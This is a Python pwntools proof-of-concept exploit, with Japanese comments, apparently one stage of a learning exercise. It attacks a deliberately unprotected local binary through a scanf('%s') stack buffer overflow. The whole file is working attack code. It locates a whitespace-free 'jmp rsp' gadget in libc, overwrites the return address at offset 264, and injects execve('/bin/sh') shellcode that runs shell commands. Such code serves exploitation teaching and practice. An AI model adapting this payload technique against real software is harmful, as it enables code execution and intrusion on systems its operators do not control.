"""exploit.py の段階。"""
from .common import *  # noqa: F401,F403
# -*- coding: utf-8 -*-
"""
hello_vuln (scanf("%s") のスタックバッファオーバーフロー) に対する PoC エクスプロイト。

戦略:
  - 保護を外してビルドした hello_vuln を対象にする
      cc -fno-stack-protector -no-pie -z execstack -g -O0 -o hello_vuln hello.c
  - NX 無効(実行可能スタック)なので、スタック上に置いたシェルコードを実行する。
  - スタックの絶対アドレスは知らなくてよい:
    main の `ret` 直後は RSP がシェルコードの先頭を指すので、
    戻りアドレスを libc 内の `jmp rsp` ガジェットにすれば RSP=シェルコードへ飛ぶ。
  - scanf("%s") は空白(0x09,0x0a,0x0b,0x0c,0x0d,0x20)で入力が切れるため、
    ペイロード全体にこれらのバイトを含めてはならない。
      * コマンド文字列にスペースを使えないので ${IFS} で代用している。

注意: 学習・検証目的のみ。自分が管理する環境でのみ使用すること。
"""


# ---- 設定 -------------------------------------------------------------

BINARY = "hello_vuln"
OFFSET = 264            # gdb で特定: buf[256] + 保存RBP[8] = 264 で戻りアドレスに到達
# 起動した /bin/sh に実行させるコマンド(空白禁止 → ${IFS} でスペースを表現)
CMD = "id;hostname;echo${IFS}PWNED_BY_HELLO_EXPLOIT"
# ----------------------------------------------------------------------


WHITESPACE = b"\t\n\x0b\x0c\r "  # scanf("%s") を止めてしまうバイト


def find_jmp_rsp(libc):
    """libc 内の `jmp rsp` ガジェットのうち、アドレスに空白バイトを含まないものを返す。"""
    needle = asm("jmp rsp")  # ff e4
    for addr in libc.search(needle):           # 既にリベース済みアドレス
        if not any(b in WHITESPACE for b in p64(addr)):
            return addr
    log.error("空白バイトを含まない jmp rsp ガジェットが見つかりませんでした")


def main():
    elf = ELF(binary(BINARY), checksec=False)

    # この題材はアドレスをリークしないので、検証用に ASLR を止めて起動する。
    # aarch64 ホストでは qemu 越しになるため、ヘルパーが `setarch -R` で代用する
    # （実測: ゲストの SP と libc の配置が 3 回とも一致した）。
    io = spawn(BINARY)
    libc = libc_for(io.pid)             # qemu プロセスの maps から libc のベースを取る
    log.info("libc base = %#x", libc.address)

    jmp_rsp = find_jmp_rsp(libc)
    log.info("jmp rsp   = %#x", jmp_rsp)

    shellcode = asm(shellcraft.execve("/bin/sh", ["/bin/sh", "-c", CMD], 0))

    # 空白バイトが混じっていないか検査(混じると scanf %s でペイロードが切れる)
    bad = sorted({b for b in (p64(jmp_rsp) + shellcode) if b in WHITESPACE})
    if bad:
        log.error("ペイロードに空白バイトが含まれています: %r", bad)

    payload = flat(
        b"A" * OFFSET,   # buf を埋めて保存RBPまで上書き
        p64(jmp_rsp),    # 戻りアドレス → jmp rsp
        shellcode,       # RSP が指す位置 = ここから実行される
    )
    log.info("payload len = %d", len(payload))

    io.sendline(payload)   # トークン送出(末尾の改行でトークンを終端)
    io.shutdown("send")    # EOF → while ループ終了 → main が ret → シェルコード起動

    out = io.recvall(timeout=3)
    # 先頭は buf のエコー(A...)。改行以降が起動したシェルの出力。
    body = out.split(b"\n", 1)[-1].decode(errors="replace").strip()
    log.success("起動した /bin/sh の出力:\n%s", body)


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # print だけで終わる段階は成功扱い
        return True
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
